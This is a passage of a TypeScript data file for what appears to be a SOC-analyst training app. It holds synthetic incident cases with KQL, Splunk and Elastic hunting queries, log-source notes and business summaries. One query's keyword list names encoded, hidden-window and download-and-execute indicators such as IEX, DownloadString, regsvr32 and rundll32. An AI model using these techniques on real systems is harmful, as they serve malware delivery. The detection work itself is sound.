      title: 'Office application spawning PowerShell (Elastic equivalent)',
      language: 'elastic',
      dataSource: 'Elastic Defend process events (logs-endpoint.events.process)',
      query: [
        'FROM logs-endpoint.events.process',
        '| WHERE process.parent.name IN ("winword.exe", "excel.exe", "outlook.exe")',
        '    AND process.name IN ("powershell.exe", "pwsh.exe", "cmd.exe")',
        '| KEEP @timestamp, host.name, user.name, process.parent.name, process.name, process.command_line',
        '| SORT @timestamp ASC',
      ].join('\n'),
      goal: 'Elastic (ES|QL) equivalent over endpoint process events.',
      truePositive: 'Endpoint process documents where an Office parent spawns an interpreter.',
      falsePositives: 'Legitimate automation; validate the command line and user.',
      interpretation: 'Expresses the same detection idea in Elastic ES|QL for portability.',
      status: 'educational_example',
      relatedEvidenceIds: ['c1-ev-proctree'],
    },
  ],
  'case-impossible-travel': [
    {
      id: 'c2-q-kql',
      title: 'Failed sign-ins followed by a success',
      language: 'kql',
      dataSource: 'SigninLogs (Microsoft Entra ID)',
      query: [
        'SigninLogs',
        '| where TimeGenerated > ago(24h)',
        '| summarize Failures = countif(ResultType != 0),',
        '            Successes = countif(ResultType == 0),',
        '            FirstSuccess = minif(TimeGenerated, ResultType == 0)',
        '    by UserPrincipalName, IPAddress',
        '| where Failures >= 5 and Successes > 0',
        '| order by FirstSuccess asc',
      ].join('\n'),
      goal: 'Surface accounts with a burst of failed sign-ins immediately followed by a success (possible guessing/spray that landed).',
      truePositive:
        'An account shows several failures then a success from an unusual IP/location in a short window.',
      falsePositives:
        'A shared VPN/CGNAT egress IP used by many users; a user fat-fingering the password before success; a device retrying stale/cached credentials; genuine travel. Correlate with the MFA result, device, and known-travel context before escalating.',
      interpretation:
        'Frames the impossible-travel triage: the pattern is suspicious but VPN, travel, and stale-credential explanations must be ruled out — exactly what the MFA evidence and decision journal address.',
      status: 'educational_example',
      relatedEvidenceIds: ['c2-ev-signin1', 'c2-ev-signin2', 'c2-ev-mfa'],
      relatedFindingIds: ['c2-f-1'],
    },
  ],
  'case-malware-edr': [
    {
      id: 'c3-q-kql',
      title: 'Suspicious binary executing from a user-writable path',
      language: 'kql',
      dataSource: 'DeviceProcessEvents (Microsoft Defender for Endpoint)',
      query: [
        'DeviceProcessEvents',
        '| where Timestamp > ago(7d)',
        '| where FolderPath has_any (@"\\Users\\", @"\\AppData\\", @"\\Temp\\", @"\\ProgramData\\")',
        '| where ProcessCommandLine has_any ("-enc", "-w hidden", "IEX", "DownloadString", "regsvr32", "rundll32")',
        '| project Timestamp, DeviceName, AccountName, FolderPath, FileName, ProcessCommandLine, SHA256',
        '| order by Timestamp asc',
      ].join('\n'),
      goal: 'Find binaries executing from user-writable directories with suspicious command-line indicators, matching the EDR alert.',
      truePositive:
        'A non-standard executable runs from Users/AppData/Temp with encoded/download/LOLBin arguments on the developer workstation.',
      falsePositives:
        'Developer tooling, installers, and portable apps legitimately run from these paths. Confirm the file-hash reputation and code signing before acting.',
      interpretation:
        'Supports the malicious-execution finding and lets the analyst pivot on the file hash captured in evidence.',
      status: 'validated_sample',
      relatedEvidenceIds: ['c3-ev-proctree', 'c3-ev-hash'],
      relatedFindingIds: ['c3-f-1'],
    },
    {
      id: 'c3-q-spl',
      title: 'Scope a known-bad file hash across endpoints (Splunk equivalent)',
      language: 'spl',
      dataSource: 'Sysmon EventCode=1 (Process Create) via Splunk',
      query: [
        'index=endpoint sourcetype=sysmon EventCode=1 Hashes="*SHA256=<synthetic-hash>*"',
        '| stats count min(_time) as first_seen max(_time) as last_seen values(host) as hosts by Image',
        '| sort - count',
      ].join('\n'),
      goal: 'Size the incident by finding every host where the flagged file hash executed.',
      truePositive: 'The hash appears on additional hosts beyond the initial detection.',
      falsePositives:
        'Hash collisions are effectively impossible; benign only if the hash was mis-attributed. Verify against the original detection and threat-intel.',
      interpretation:
        'Turns a single-host EDR alert into a scoping question — did this run elsewhere? — supporting the reimage/containment decision.',
      status: 'educational_example',
      relatedEvidenceIds: ['c3-ev-hash', 'c3-ev-hunt'],
    },
  ],
}

/** Log/data source coverage per case (synthetic, educational). */
const demoLogSourcesByCase: Record<string, LogSource[]> = {
  'case-ps-outlook': [
    {
      id: 'c1-ls-edr',
      name: 'DeviceProcessEvents (Microsoft Defender for Endpoint)',
      category: 'endpoint',
      proves: 'Process parent/child chains, command lines, and file executions on the host.',
      limitations:
        'Only covers onboarded endpoints; encoded command lines still need decoding; no email-body content.',
      exampleFields: 'InitiatingProcessFileName, FileName, ProcessCommandLine, SHA256',
      relatedEvidenceIds: ['c1-ev-proctree'],
    },
    {
      id: 'c1-ls-email',
      name: 'Email gateway logs',
      category: 'email_gateway',
      proves: 'Inbound message metadata: sender, subject, attachment names, and delivery verdict.',
      limitations: 'Attachment content may not be retained; does not show what the user did after delivery.',
      relatedEvidenceIds: ['c1-ev-email'],
    },
    {
      id: 'c1-ls-egress',
      name: 'Firewall / proxy egress logs',
      category: 'proxy_dns',
      proves: 'Outbound connections toward the suspected command-and-control destination.',
      limitations: 'Encrypted traffic hides payloads; NAT can obscure the true source host.',
      relatedEvidenceIds: ['c1-ev-netconn'],
    },
  ],
  'case-impossible-travel': [
    {
      id: 'c2-ls-signin',
      name: 'Entra ID sign-in logs',
      category: 'identity',
      proves:
        'Interactive/non-interactive sign-ins, result codes, IP/location, and MFA / Conditional Access outcomes.',
      limitations:
        'Geo-IP is approximate; VPN egress IPs can look foreign; legacy authentication may bypass some controls.',
      exampleFields: 'UserPrincipalName, IPAddress, ResultType, MfaDetail, ConditionalAccessStatus',
      relatedEvidenceIds: ['c2-ev-signin1', 'c2-ev-signin2', 'c2-ev-mfa'],
    },
    {
      id: 'c2-ls-audit',
      name: 'Entra ID audit logs',
      category: 'cloud_audit',
      proves: 'Account changes, MFA registration, and risky-sign-in remediation actions.',
      limitations: 'Shows identity-plane events only, not the content of a session.',
    },
  ],
  'case-malware-edr': [
    {
      id: 'c3-ls-edr',
      name: 'EDR telemetry (process / file / persistence events)',
      category: 'endpoint',
      proves: 'Process executions, file writes, persistence mechanisms, and the detection verdict on the affected workstation.',
      limitations: 'Covers onboarded endpoints only; a tampered or offline sensor leaves gaps; hash reputation still needs separate validation.',
      exampleFields: 'FileName, FolderPath, SHA256, ProcessCommandLine',
      relatedEvidenceIds: ['c3-ev-detection', 'c3-ev-proctree', 'c3-ev-persistence'],
    },
    {
      id: 'c3-ls-dns',
      name: 'DNS / proxy logs',
      category: 'proxy_dns',
      proves: 'Outbound resolution and beaconing attempts from the affected host.',
      limitations: 'Encrypted DNS or direct-to-IP traffic can bypass it; NAT can blur the source host.',
      relatedEvidenceIds: ['c3-ev-network'],
    },
  ],
  'case-suspicious-admin': [
    {
      id: 'c4-ls-audit',
      name: 'Cloud audit logs (admin actions)',
      category: 'cloud_audit',
      proves: 'Role changes, mailbox search activity, and which admin account performed each action.',
      limitations: 'Shows what happened, not intent — authorization still needs change-ticket correlation.',
      relatedEvidenceIds: ['c4-ev-role', 'c4-ev-search'],
    },
    {
      id: 'c4-ls-signin',
      name: 'Entra ID sign-in logs',
      category: 'identity',
      proves: 'When and from where the admin account signed in, and the MFA outcome.',
      limitations: 'Geo-IP is approximate; shared admin workstations can obscure the actual operator.',
      relatedEvidenceIds: ['c4-ev-signin'],
    },
    {
      id: 'c4-ls-tickets',
      name: 'Change management tickets',
      category: 'other',
      proves: 'Whether the privileged activity was requested and approved.',
      limitations: 'Emergency changes may be documented late or not at all.',
      relatedEvidenceIds: ['c4-ev-ticket'],
    },
  ],
  'case-cloud-exfil-sharing': [
    {
      id: 'c5-ls-audit',
      name: 'Cloud audit logs (storage / sharing)',
      category: 'cloud_audit',
      proves: 'External sharing events, link creation, and access to storage resources.',
      limitations: 'May not capture downloads by anonymous-link recipients; retention varies by plan.',
      relatedEvidenceIds: ['c5-ev-share', 'c5-ev-downloads'],
    },
    {
      id: 'c5-ls-dlp',
      name: 'Cloud DLP alerts',
      category: 'cloud_audit',
      proves: 'Policy matches on sensitive data leaving via sharing.',
      limitations: 'False positives on internal-looking but non-sensitive files; depends on classification coverage.',
      relatedEvidenceIds: ['c5-ev-alert'],
    },
  ],
}

/** Plain-language business/stakeholder summaries per case (synthetic). */
const demoBusinessSummaryByCase: Record<string, string> = {
  'case-ps-outlook':
    "A user's email interaction appears to have triggered suspicious script execution on their workstation. This is consistent with phishing-based initial access and was contained; it should be reviewed before closure to confirm no data was taken.",
  'case-impossible-travel':
    'An account showed several failed logins followed by a success from an unusual location. This may indicate password guessing, but common benign causes (VPN, travel, a saved password retrying) must be ruled out. MFA held, so immediate risk is limited pending review.',
  'case-malware-edr':
    'Security tooling stopped a suspicious program on a developer workstation before confirmed damage. The machine was isolated and is being rebuilt as a precaution; checks on other machines found no spread. Some follow-up work remains to confirm nothing was taken.',
  'case-suspicious-admin':
    'An administrator account made privileged changes outside the normal change process. The activity was reviewed against tickets and sign-in records to determine whether it was authorized work or account misuse before deciding on escalation.',
  'case-cloud-exfil-sharing':
    'An internal-looking cloud storage location was shared in a way that could be reached from outside the organization. The exposure was limited and the share was disabled; business impact depends on the sensitivity of the files and should be confirmed with the data owner.',
}

/** Additional framework tags (NIST CSF / CIS / ISO 27001) per MITRE mapping id. */
const demoFrameworkByMapping: Record<string, { nistCsf?: NistCsfFunction; cisControl?: string; iso27001?: string }> = {
  'c1-mt-1': { nistCsf: 'detect', cisControl: 'Email and Web Browser Protections', iso27001: 'logging and monitoring' },
  'c1-mt-2': { nistCsf: 'detect', cisControl: 'Malware Defenses', iso27001: 'access control' },
  'c2-mt-1': { nistCsf: 'protect', cisControl: 'Account Management', iso27001: 'access control' },
  'c3-mt-1': { nistCsf: 'respond', cisControl: 'Malware Defenses', iso27001: 'incident management' },
  'c4-mt-1': { nistCsf: 'detect', cisControl: 'Audit Log Management', iso27001: 'logging and monitoring' },
  'c5-mt-1': { nistCsf: 'protect', cisControl: 'Data Protection', iso27001: 'access control' },
}

/**
 * Portfolio metadata per sample case: the job-market skills each case
 * demonstrates. Kept as short arrays + one reviewer-facing sentence.
 */
const demoPortfolioByCase: Record<string, PortfolioMeta> = {
  'case-ps-outlook': {
    skillsDemonstrated: ['SOC triage', 'email-to-endpoint investigation', 'KQL / SPL / Elastic reasoning', 'evidence handling', 'MITRE mapping', 'report writing'],
    roleAlignment: ['SOC Analyst', 'Detection Analyst', 'Junior Incident Response'],
    toolsAndConcepts: ['Defender process events', 'email gateway logs', 'Sysmon via Splunk', 'Elastic ES|QL'],
    frameworksCovered: ['MITRE ATT&CK', 'NIST CSF', 'CIS Controls', 'ISO 27001'],
    portfolioValue: 'Shows SOC triage, query-backed endpoint investigation, evidence linking, MITRE/NIST/CIS mapping, and report-ready remediation.',
  },
  'case-impossible-travel': {
    skillsDemonstrated: ['identity security', 'sign-in log analysis', 'false-positive analysis', 'MFA / Conditional Access thinking', 'incident triage'],
    roleAlignment: ['SOC Analyst', 'Security Operations Analyst', 'Junior Incident Response'],
    toolsAndConcepts: ['Entra ID sign-in logs', 'Entra ID audit logs', 'KQL'],
    frameworksCovered: ['MITRE ATT&CK', 'NIST CSF', 'CIS Controls', 'ISO 27001'],
    portfolioValue: 'Shows Entra ID sign-in analysis with benign-explanation testing (VPN, travel, stale credentials) and a defensible closure.',
  },
  'case-malware-edr': {
    skillsDemonstrated: ['endpoint investigation', 'process / file evidence', 'scoping with hash pivots', 'containment planning', 'false-positive thinking'],
    roleAlignment: ['SOC Analyst', 'Detection Analyst', 'Junior Incident Response'],
    toolsAndConcepts: ['EDR telemetry', 'file hash scoping', 'Splunk SPL', 'DNS / proxy logs'],
    frameworksCovered: ['MITRE ATT&CK', 'NIST CSF', 'CIS Controls'],
    portfolioValue: 'Shows EDR alert triage, cross-host hash scoping, persistence review, and a containment / reimage decision.',
  },
  'case-suspicious-admin': {
    skillsDemonstrated: ['privileged activity review', 'audit log analysis', 'access control review', 'risk explanation'],
    roleAlignment: ['SOC Analyst', 'Technical Security Analyst', 'Junior Security Consultant'],
    toolsAndConcepts: ['cloud audit logs', 'Entra ID sign-in logs', 'change-ticket correlation'],
    frameworksCovered: ['MITRE ATT&CK', 'NIST CSF', 'CIS Controls', 'ISO 27001'],
    portfolioValue: 'Shows separating authorized administration from account misuse using audit logs, change approvals, and escalation reasoning.',
  },
  'case-cloud-exfil-sharing': {
    skillsDemonstrated: ['cloud security basics', 'data exposure assessment', 'cloud audit log analysis', 'business impact writing', 'remediation planning'],
    roleAlignment: ['SOC Analyst', 'Security Operations Analyst', 'Junior Security Consultant'],
    toolsAndConcepts: ['cloud audit logs', 'cloud DLP alerts', 'sharing / access control review'],
    frameworksCovered: ['MITRE ATT&CK', 'NIST CSF', 'CIS Controls', 'ISO 27001'],
    portfolioValue: 'Shows cloud sharing-exposure triage, DLP alert handling, honest uncertainty wording, and business-impact-driven remediation.',
  },
  'case-internet-vuln': {
    skillsDemonstrated: ['vulnerability management', 'exposure analysis', 'severity vs business risk', 'remediation tracking', 'verification'],
    roleAlignment: ['Vulnerability Management Analyst', 'Technical Security Analyst', 'SOC Analyst'],
    toolsAndConcepts: ['vulnerability scanner results', 'asset inventory / CMDB', 'firewall exposure review'],
    frameworksCovered: ['MITRE ATT&CK', 'NIST CSF', 'CIS Controls', 'ISO 27001'],
    portfolioValue: 'Shows the scanner-to-remediation workflow: exposure confirmation, risk rating, ownership, verification, and closure.',
  },
}

/** The synthetic demo cases shipped with the app (also the sample case library). */
export const demoCases: SocCase[] = demoCasesBase.map((socCase) => {
  const mitreMappings = socCase.mitreMappings.map((mapping) =>
    demoFrameworkByMapping[mapping.id] ? { ...mapping, ...demoFrameworkByMapping[mapping.id] } : mapping,
  )
  return {
    ...socCase,
    mitreMappings,
    ...(demoQueriesByCase[socCase.id] ? { queries: demoQueriesByCase[socCase.id] } : {}),
    ...(demoLogSourcesByCase[socCase.id] ? { logSources: demoLogSourcesByCase[socCase.id] } : {}),
    ...(demoBusinessSummaryByCase[socCase.id]
      ? { businessSummary: demoBusinessSummaryByCase[socCase.id] }
      : {}),
    ...(demoPortfolioByCase[socCase.id] ? { portfolio: demoPortfolioByCase[socCase.id] } : {}),
  }
})
